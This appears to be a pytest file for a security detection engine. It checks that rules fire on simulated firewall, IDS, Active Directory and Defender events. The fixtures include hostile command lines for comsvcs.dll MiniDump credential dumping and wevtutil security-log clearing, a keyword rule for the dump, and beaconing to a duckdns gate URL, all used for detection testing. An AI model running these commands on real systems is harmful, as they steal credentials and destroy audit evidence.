    ({"MERAKI-004"}, _meraki_ids("POLICY-OTHER HTTP request by IPv4 address attempt", priority="1", blocked=False)),
    ({"MERAKI-005"}, _meraki_ids("INDICATOR-COMPROMISE Suspicious .tk dns query")),
    ({"MERAKI-007"}, _meraki_ids("SENSITIVE-DATA U.S. social security numbers without dashes", signature="138:5:1")),
    ({"MERAKI-008"}, _meraki_ids("BLACKLIST User-Agent known malicious user agent BOT/0.1")),
    ({"MERAKI-009"}, _meraki_file("http://dl.example.net/tools.zip", "ZIP", "Malicious", "Blocked", "W32.Agent.Trojan::1201")),
    ({"MERAKI-010"}, _meraki_file("http://mail.example.net/invoice_2231.pdf", "PDF")),
    ({"MERAKI-011"}, _meraki_file("http://dl.example.net/setup.exe", "MS_EXE")),
    ({"MERAKI-013"}, _meraki_tls("c2-node.duckdns.org")),
    ({"MERAKI-014"}, _meraki_tls("updates.example.net", port=8443)),
    (set(), _meraki_ids("POLICY-OTHER HTTP request by IPv4 address attempt", priority="1", blocked=True)),
    (set(), _meraki_file("https://docs.google.com/viewer/report.pdf", "PDF")),
    (set(), _meraki_tls("gateway.icloud.com")),
]

def test_meraki_match_rules_fire_on_real_format_events(clean_db):
    from rules_seed import seed_rules
    from connectors import ingest_meraki_events

    seed_rules()
    for expected, raw_event in MERAKI_MATCH_CASES:
        findings = []
        for event in ingest_meraki_events([raw_event])["normalized_events"]:
            findings += evaluate_rules_for_event(event)
        assert {f.rule_id for f in findings} == expected, raw_event.get("message") or raw_event.get("uri") or raw_event.get("serverName")

SYSLOG_BASE = datetime(2026, 3, 2, 9, 0, tzinfo=timezone.utc)

def _fw_line(time, src, mac, dst, dport, allowed=True, protocol="tcp"):
    pattern = "allow all" if allowed else "deny all"
    return f"<134>1 {int(time.timestamp())}.{time.microsecond:06d}000 mx-edge firewall src={src} dst={dst} mac={mac} protocol={protocol} sport=51000 dport={dport} pattern: {pattern}"

def _url_line(time, src, mac, url, dst="198.51.100.40"):
    return f"<134>1 {int(time.timestamp())}.{time.microsecond:06d}000 mx-edge urls src={src}:51000 dst={dst}:443 mac={mac} request: GET {url}"

def _syslog_findings(lines):
    from connectors import ingest_meraki_syslog_lines
    findings = []
    for line in lines:
        for event in ingest_meraki_syslog_lines([line])["normalized_events"]:
            findings += evaluate_rules_for_event(event)
    return findings

def test_meraki_syslog_match_rules_fire_on_crafted_lines(clean_db):
    from rules_seed import seed_rules
    from database import upsert_indicator
    seed_rules()
    upsert_indicator("ipv4", "198.51.100.66", SYSLOG_BASE)
    t = SYSLOG_BASE
    cases = [
        ({"MERAKI-018"}, _fw_line(t, "10.10.20.11", "DE:AD:00:00:01:01", "198.51.100.5", 4444)),
        ({"MERAKI-018"}, _fw_line(t, "10.10.20.11", "DE:AD:00:00:01:01", "198.51.100.5", 23)),
        ({"MERAKI-019"}, _fw_line(t, "10.10.20.12", "DE:AD:00:00:01:02", "198.51.100.5", 3389)),
        ({"MERAKI-020"}, _fw_line(t, "10.10.20.13", "DE:AD:00:00:01:03", "198.51.100.5", 445)),
        ({"MERAKI-021"}, _fw_line(t, "10.10.30.14", "DE:AD:00:00:01:04", "8.8.8.8", 53, protocol="udp")),
        ({"MERAKI-022"}, _fw_line(t, "10.10.20.15", "DE:AD:00:00:01:05", "198.51.100.66", 443)),
        ({"MERAKI-023"}, _url_line(t, "10.10.20.16", "DE:AD:00:00:01:06", "https://pastebin.com/raw/x8Qk2LmP")),
        ({"MERAKI-024"}, _url_line(t, "10.10.30.17", "DE:AD:00:00:01:07", "https://www.croxyproxy.com/")),
        (set(), _fw_line(t, "10.10.20.18", "DE:AD:00:00:01:08", "10.10.10.53", 53, protocol="udp")),
        (set(), _fw_line(t, "10.10.20.18", "DE:AD:00:00:01:08", "142.250.72.14", 443)),
        (set(), _fw_line(t, "10.10.20.18", "DE:AD:00:00:01:08", "10.10.10.11", 445)),
        (set(), _url_line(t, "10.10.20.18", "DE:AD:00:00:01:08", "https://classroom.google.com/")),
    ]
    for i, (expected, line) in enumerate(cases):
        line = line.replace(f"{int(t.timestamp())}.", f"{int(t.timestamp()) + i}.")
        assert {f.rule_id for f in _syslog_findings([line])} == expected, line

def _host(n):
    upsert_device(f"device-9{n:02d}", f"ws-9{n:02d}", "workstation", mac_address=f"de:ad:00:00:02:{n:02x}")
    return f"10.10.20.{100 + n}", f"DE:AD:00:00:02:{n:02X}", f"ws-9{n:02d}"

def _assert_threshold(findings, rule_id, src_ip, evidence, hostname=None):
    fired = [f for f in findings if f.rule_id == rule_id]
    assert len(fired) == 1 and fired[0].src_ip == src_ip and len(fired[0].evidence_event_ids) == evidence
    assert fired[0].hostname == hostname
    assert {f.rule_id for f in findings} == {rule_id}

def test_meraki_016_denied_burst_threshold(clean_db):
    from rules_seed import seed_rules
    seed_rules()
    src_a, mac_a, _ = _host(1)
    src_b, mac_b, host_b = _host(2)
    below = [_fw_line(SYSLOG_BASE + timedelta(seconds=30 * i), src_a, mac_a, f"185.107.56.{i}", 6881, allowed=False) for i in range(7)]
    assert _syslog_findings(below) == []
    burst = [_fw_line(SYSLOG_BASE + timedelta(hours=1, seconds=30 * i), src_b, mac_b, f"185.107.56.{i}", 6881, allowed=False) for i in range(10)]
    _assert_threshold(_syslog_findings(burst), "MERAKI-016", src_b, 8, hostname=host_b)

def test_meraki_017_lateral_scan_threshold(clean_db):
    from rules_seed import seed_rules
    seed_rules()
    src_a, mac_a, _ = _host(3)
    src_b, mac_b, host_b = _host(4)
    ports = [445, 139, 3389, 22]
    below = [_fw_line(SYSLOG_BASE + timedelta(seconds=10 * i), src_a, mac_a, f"10.10.10.{11 + i}", ports[i % 4]) for i in range(9)]
    assert _syslog_findings(below) == []
    scan = [_fw_line(SYSLOG_BASE + timedelta(hours=1, seconds=10 * i), src_b, mac_b, f"10.10.20.{11 + i}", ports[i % 4]) for i in range(12)]
    _assert_threshold(_syslog_findings(scan), "MERAKI-017", src_b, 10, hostname=host_b)

def test_meraki_025_beaconing_threshold(clean_db):
    from rules_seed import seed_rules
    seed_rules()
    src_a, mac_a, _ = _host(5)
    src_b, mac_b, host_b = _host(6)
    below = [_url_line(SYSLOG_BASE + timedelta(seconds=90 * i), src_a, mac_a, "https://update-check.duckdns.org/gate.php") for i in range(5)]
    assert _syslog_findings(below) == []
    beacon = [_url_line(SYSLOG_BASE + timedelta(hours=1, seconds=90 * i), src_b, mac_b, "https://update-check.duckdns.org/gate.php") for i in range(8)]
    _assert_threshold(_syslog_findings(beacon), "MERAKI-025", src_b, 6, hostname=host_b)

# BYOD / guest devices aren't in inventory - no hostname, but the count rules must still fire on their IP
def test_meraki_syslog_count_rules_fire_for_devices_not_in_inventory(clean_db):
    from rules_seed import seed_rules
    seed_rules()
    unknown_mac = "02:11:22:33:44:55"
    burst = [_fw_line(SYSLOG_BASE + timedelta(seconds=30 * i), "10.10.30.201", unknown_mac, f"185.107.56.{i}", 6881, allowed=False) for i in range(8)]
    _assert_threshold(_syslog_findings(burst), "MERAKI-016", "10.10.30.201", 8)
    ports = [445, 139, 3389, 22]
    scan = [_fw_line(SYSLOG_BASE + timedelta(hours=1, seconds=10 * i), "10.10.30.202", unknown_mac, f"10.10.20.{11 + i}", ports[i % 4]) for i in range(10)]
    _assert_threshold(_syslog_findings(scan), "MERAKI-017", "10.10.30.202", 10)
    beacon = [_url_line(SYSLOG_BASE + timedelta(hours=2, seconds=90 * i), "10.10.30.203", unknown_mac, "https://update-check.duckdns.org/gate.php") for i in range(6)]
    _assert_threshold(_syslog_findings(beacon), "MERAKI-025", "10.10.30.203", 6)

# a DHCP-reassigned IP inside one window could be two machines - name neither rather than the wrong one
def test_count_rule_leaves_hostname_empty_when_window_spans_two_hosts(clean_db):
    from rules_seed import seed_rules
    seed_rules()
    _, mac_a, _ = _host(7)
    _, mac_b, _ = _host(8)
    shared_ip = "10.10.30.210"
    burst = [_fw_line(SYSLOG_BASE + timedelta(seconds=30 * i), shared_ip, mac_a if i < 4 else mac_b, f"185.107.56.{i}", 6881, allowed=False) for i in range(8)]
    _assert_threshold(_syslog_findings(burst), "MERAKI-016", shared_ip, 8)

# real seeded thresholds for the new AD count rules: one below stays quiet, past it fires exactly once
from simulator import ad_events as ad_sim
from connectors import ingest_ad_events
from rules_seed import seed_rules

def _ad_replay(events) -> list:
    seed_rules()
    findings = []
    for raw in events:
        for normalized in ingest_ad_events([raw])["normalized_events"]:
            findings += evaluate_rules_for_event(normalized)
    return findings

def _who(external_id: str = "user-001", username: str = "mary.smith"):
    upsert_identity(external_id, username, username)
    return {"external_id": external_id, "username": username}

def _fired(findings, rule_id: str) -> int:
    return len([f for f in findings if f.rule_id == rule_id])

def test_auth_017_lockouts_one_below_threshold_stay_quiet(clean_db):
    upsert_device("device-011", "ws-011", "workstation")
    who = _who()
    assert _fired(_ad_replay([ad_sim.build_lockout_event(BASE_TIME + timedelta(minutes=i), who, "ws-011") for i in range(2)]), "AUTH-017") == 0

def test_auth_017_lockouts_past_threshold_fire_once(clean_db):
    upsert_device("device-011", "ws-011", "workstation")
    who = _who()
    assert _fired(_ad_replay([ad_sim.build_lockout_event(BASE_TIME + timedelta(minutes=i), who, "ws-011") for i in range(4)]), "AUTH-017") == 1

def test_kerb_002_rc4_tickets_one_below_threshold_stay_quiet(clean_db):
    who = _who()
    events = [ad_sim.build_service_ticket_event(BASE_TIME + timedelta(seconds=30 * i), who, "cifs/fileserver-026", "10.10.20.11", encryption="0x17") for i in range(4)]
    assert _fired(_ad_replay(events), "KERB-002") == 0

def test_kerb_002_rc4_tickets_past_threshold_fire_once(clean_db):
    who = _who()
    events = [ad_sim.build_service_ticket_event(BASE_TIME + timedelta(seconds=30 * i), who, "cifs/fileserver-026", "10.10.20.11", encryption="0x17") for i in range(6)]
    assert _fired(_ad_replay(events), "KERB-002") == 1

def test_acct_001_account_creations_one_below_threshold_stay_quiet(clean_db):
    who = _who()
    events = [ad_sim.build_account_created_event(BASE_TIME + timedelta(minutes=i), who, f"svc.n{i}") for i in range(4)]
    assert _fired(_ad_replay(events), "ACCT-001") == 0

def test_acct_001_account_creations_past_threshold_fire_once(clean_db):
    who = _who()
    events = [ad_sim.build_account_created_event(BASE_TIME + timedelta(minutes=i), who, f"svc.n{i}") for i in range(6)]
    assert _fired(_ad_replay(events), "ACCT-001") == 1

from simulator import defender_events as def_sim
from connectors import ingest_defender_events

def _renames(n: int) -> list:
    upsert_identity("user-011", "mary.smith", "Mary Smith")
    who, host = {"external_id": "user-011", "username": "mary.smith"}, {"external_id": "device-011", "hostname": "ws-011"}
    return [def_sim.build_file_event(i + 1, BASE_TIME + timedelta(seconds=5 * i), who, host, "FileRenamed", f"f{i}.locked", f"C:\\Users\\user-011\\f{i}.locked", "x.exe", f"f{i}")
            for i in range(n)]

def _defender_replay(events) -> list:
    seed_rules()
    findings = []
    for raw in events:
        for normalized in ingest_defender_events([raw])["normalized_events"]:
            findings += evaluate_rules_for_event(normalized)
    return findings

def test_defend_019_renames_one_below_threshold_stay_quiet(clean_db):
    assert _fired(_defender_replay(_renames(19)), "DEFEND-019") == 0

def test_defend_019_renames_past_threshold_fire_once(clean_db):
    assert _fired(_defender_replay(_renames(25)), "DEFEND-019") == 1

# review fixes: rules behave on real-shaped events
def test_priv_002_covers_builtin_operator_groups(clean_db):
    who = _who()
    events = [ad_sim.build_group_add_event(BASE_TIME + timedelta(hours=i), who, who, group) for i, group in enumerate(["Backup Operators", "Account Operators", "Server Operators"])]
    assert _fired(_ad_replay(events), "PRIV-002") == 3

def test_auth_020_ignores_routine_network_logons_to_the_dc(clean_db):
    _dc_and_servers()
    who = _who()
    routine = ad_sim.build_logon_event(BASE_TIME, who, "dc01", "10.10.30.14", 3, workstation="ws-012")
    interactive = ad_sim.build_logon_event(BASE_TIME + timedelta(hours=1), who, "dc01", "10.10.30.14", 10, workstation="ws-012")
    assert _fired(_ad_replay([routine]), "AUTH-020") == 0
    assert _fired(_ad_replay([interactive]), "AUTH-020") == 1

def test_defend_016_ignores_onedrive_run_key_write(clean_db):
    upsert_identity("user-011", "mary.smith", "Mary Smith")
    who, host = {"external_id": "user-011", "username": "mary.smith"}, {"external_id": "device-011", "hostname": "ws-011"}
    onedrive = def_sim.build_registry_event(1, BASE_TIME, who, host, def_sim.RUN_KEY, "OneDrive", "C:\\\\Users\\\\user-011\\\\AppData\\\\Local\\\\Microsoft\\\\OneDrive\\\\OneDrive.exe /background", "onedrive.exe")
    reg = def_sim.build_registry_event(2, BASE_TIME + timedelta(hours=1), who, host, def_sim.RUN_KEY, "Updater", "C:\\\\Users\\\\Public\\\\u.exe", "reg.exe")
    assert _fired(_defender_replay([onedrive]), "DEFEND-016") == 0
    assert _fired(_defender_replay([reg]), "DEFEND-016") == 1

# minor fixes from the rules-to-100 review
from rule_engine import _matches_selection

def _attrs_event(**attributes):
    return NormalizedEvent(raw_event_id=0, source="ad", category="authentication", action="logon", outcome="success", attributes=attributes, event_time=BASE_TIME)

def test_startswith_selection_rejects_lookalike_public_prefix():
    selection = {"IpAddress": {"startswith": "10.10.30."}}
    assert _matches_selection(_attrs_event(IpAddress="10.10.30.14"), selection)
    assert not _matches_selection(_attrs_event(IpAddress="110.10.30.14"), selection)
    assert not _matches_selection(_attrs_event(IpAddress=None), selection)

def test_contains_any_and_contains_all_selection():
    selection = {"cmd": {"contains_all": ["comsvcs"], "contains_any": ["minidump", "#24"]}}
    assert _matches_selection(_attrs_event(cmd="rundll32.exe C:\\Windows\\System32\\comsvcs.dll,#24 624 l.dmp full"), selection)
    assert _matches_selection(_attrs_event(cmd="rundll32 comsvcs.dll MiniDump 624 l.dmp full"), selection)
    assert not _matches_selection(_attrs_event(cmd="rundll32 comsvcs.dll,DllRegisterServer"), selection)
    assert not _matches_selection(_attrs_event(cmd="rundll32 shell32.dll,#24"), selection)

def _dc_and_servers():
    upsert_device("device-dc01", "dc01", "domain_controller")
    upsert_device("device-026", "storage-026", "server")
    upsert_device("device-012", "ws-012", "workstation")

def test_auth_020_ignores_public_lookalike_of_student_vlan(clean_db):
    _dc_and_servers()
    who = _who()
    assert _fired(_ad_replay([ad_sim.build_logon_event(BASE_TIME, who, "dc01", "110.10.30.14", 10, workstation="ws-012")]), "AUTH-020") == 0

def test_auth_019_fires_on_server_without_server_in_its_name(clean_db):
    _dc_and_servers()
    who = _who()
    assert _fired(_ad_replay([ad_sim.build_logon_event(BASE_TIME, who, "storage-026", "10.10.30.14", 10, workstation="ws-012")]), "AUTH-019") == 1

def test_auth_019_ignores_rdp_between_workstations(clean_db):
    _dc_and_servers()
    who = _who()
    assert _fired(_ad_replay([ad_sim.build_logon_event(BASE_TIME, who, "ws-012", "10.10.30.14", 10, workstation="ws-013")]), "AUTH-019") == 0

def test_kerb_001_flags_rc4_tgt_with_preauth_not_kerberoast_tickets(clean_db):
    who = _who()
    roast = [ad_sim.build_service_ticket_event(BASE_TIME + timedelta(seconds=30 * i), who, "cifs/fileserver-026", "10.10.20.11", encryption="0x17") for i in range(5)]
    assert _fired(_ad_replay(roast), "KERB-001") == 0
    assert _fired(_ad_replay(ad_sim.scenario_overpass_the_hash(BASE_TIME + timedelta(hours=1), who, {"ip": "10.10.20.11"})), "KERB-001") == 1
    assert _fired(_ad_replay(ad_sim.scenario_asrep_roast(BASE_TIME + timedelta(hours=2), who, {"ip": "10.10.20.11"})), "KERB-001") == 0

def test_audit_002_replaces_xsrc_007(clean_db):
    who = _who()
    add = ad_sim.build_group_add_event(BASE_TIME, who, who, "Administrators", computer="ws-011.corp.local")
    add["EventData"]["MemberName"] = "-"
    findings = _ad_replay([add, ad_sim.build_log_cleared_event(BASE_TIME + timedelta(minutes=3), who, computer="ws-011")])
    assert _fired(findings, "AUDIT-002") == 1 and _fired(findings, "XSRC-007") == 0

def _process(report_id: int, file_name: str, command_line: str):
    upsert_identity("user-011", "mary.smith", "Mary Smith")
    who, host = {"external_id": "user-011", "username": "mary.smith"}, {"external_id": "device-011", "hostname": "ws-011"}
    return def_sim.build_process_event(report_id, BASE_TIME + timedelta(hours=report_id), who, host, file_name, f"C:\\Windows\\System32\\{file_name}", command_line)

def test_defend_021_catches_comsvcs_ordinal_form(clean_db):
    raw = _process(1, "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, #24 624 C:\\Temp\\l.dmp full")
    assert _fired(_defender_replay([raw]), "DEFEND-021") == 1

def test_defend_023_catches_clear_log_long_form(clean_db):
    raw = _process(2, "wevtutil.exe", "wevtutil.exe clear-log Security")
    assert _fired(_defender_replay([raw]), "DEFEND-023") == 1

def test_db_side_matching_honors_text_operators(clean_db):
    from database import get_normalized_events_matching
    identity = upsert_identity("user-011", "mary.smith", "Mary Smith")
    for cmd in ("rundll32 comsvcs.dll,#24 1 l.dmp full", "rundll32 comsvcs.dll,DllRegisterServer", "rundll32 shell32.dll,#24"):
        _make_normalized_event(identity.id, "process_execution", "process_created", {"cmd": cmd, "ip": "110.10.30.4"}, event_time=BASE_TIME)
    window = (BASE_TIME - timedelta(minutes=1), BASE_TIME + timedelta(minutes=1))
    hits = get_normalized_events_matching({"cmd": {"contains_all": ["comsvcs"], "contains_any": ["minidump", "#24"]}}, "identity_id", identity.id, *window)
    assert [e.attributes["cmd"] for e in hits] == ["rundll32 comsvcs.dll,#24 1 l.dmp full"]
    assert get_normalized_events_matching({"ip": {"startswith": "10.10.30."}}, "identity_id", identity.id, *window) == []

def test_auth_017_ignores_lockout_burst_called_from_a_server(clean_db):
    upsert_device("device-027", "appserver-027", "server")
    who = _who()
    lockouts = [ad_sim.build_lockout_event(BASE_TIME + timedelta(minutes=i), who, "appserver-027") for i in range(4)]
    assert _fired(_ad_replay(lockouts), "AUTH-017") == 0
